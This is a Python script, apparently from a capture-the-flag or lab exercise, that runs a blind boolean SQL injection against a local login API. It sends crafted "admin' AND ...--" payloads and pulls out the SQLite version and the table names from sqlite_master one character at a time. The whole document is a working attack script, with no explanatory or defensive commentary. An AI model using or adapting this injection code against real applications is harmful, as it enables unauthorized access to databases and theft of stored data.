import urllib.request
import urllib.parse
import string

def test_user(payload):
    url = "http://127.0.0.1:26787/api/login?user=" + urllib.parse.quote(payload) + "&name=test"
    try:
        with urllib.request.urlopen(url, timeout=5) as r:
            data = r.read().decode()
            return data
    except:
        return None

def is_true(payload):
    r = test_user(payload)
    if r is None:
        return False
    return "' AND" not in r and "' OR" not in r

# First, find the SQLite version
def test_char(condition_template, char_idx):
    """Test a specific position using binary search"""
    for c in string.printable:
        if c in "'\"\\":
            continue
        payload = condition_template.replace("{c}", c)
        if is_true(payload):
            return c
    return None

# Check SQLite version
print("Checking SQLite version...")
# sqlite_version() returns something like "3.45.1"
# Let's check length first by testing if len > N
for length in range(1, 20):
    payload = f"admin' AND (SELECT length(sqlite_version()))={length}--"
    if is_true(payload):
        print(f"sqlite_version() length: {length}")
        break

# Extract characters of the version
version = ""
charset = "0123456789."
for pos in range(1, 20):
    found = False
    for c in charset:
        payload = f"admin' AND substr(sqlite_version(),{pos},1)='{c}--"
        if is_true(payload):
            version += c
            found = True
            break
    if not found:
        break
print(f"SQLite version: {version}")

# Find table names
print("\nEnumerating tables...")
for tbl_idx in range(0, 10):
    # Check if table exists at this index
    # Get table name length
    for length in range(1, 50):
        payload = f"admin' AND (SELECT length(name) FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx})={length}--"
        if is_true(payload):
            print(f"Table {tbl_idx} name length: {length}")
            # Extract name
            name = ""
            for pos in range(1, length+1):
                for c in string.ascii_lowercase + string.ascii_uppercase + string.digits + "_":
                    payload = f"admin' AND (SELECT substr(name,{pos},1) FROM sqlite_master WHERE type='table' ORDER BY name LIMIT 1 OFFSET {tbl_idx})='{c}--"
                    if is_true(payload):
                        name += c
                        break
            print(f"  Table {tbl_idx}: {name}")
            break
    else:
        if tbl_idx == 0:
            print("  No tables found!")
        break

print("\nDone phase 1")

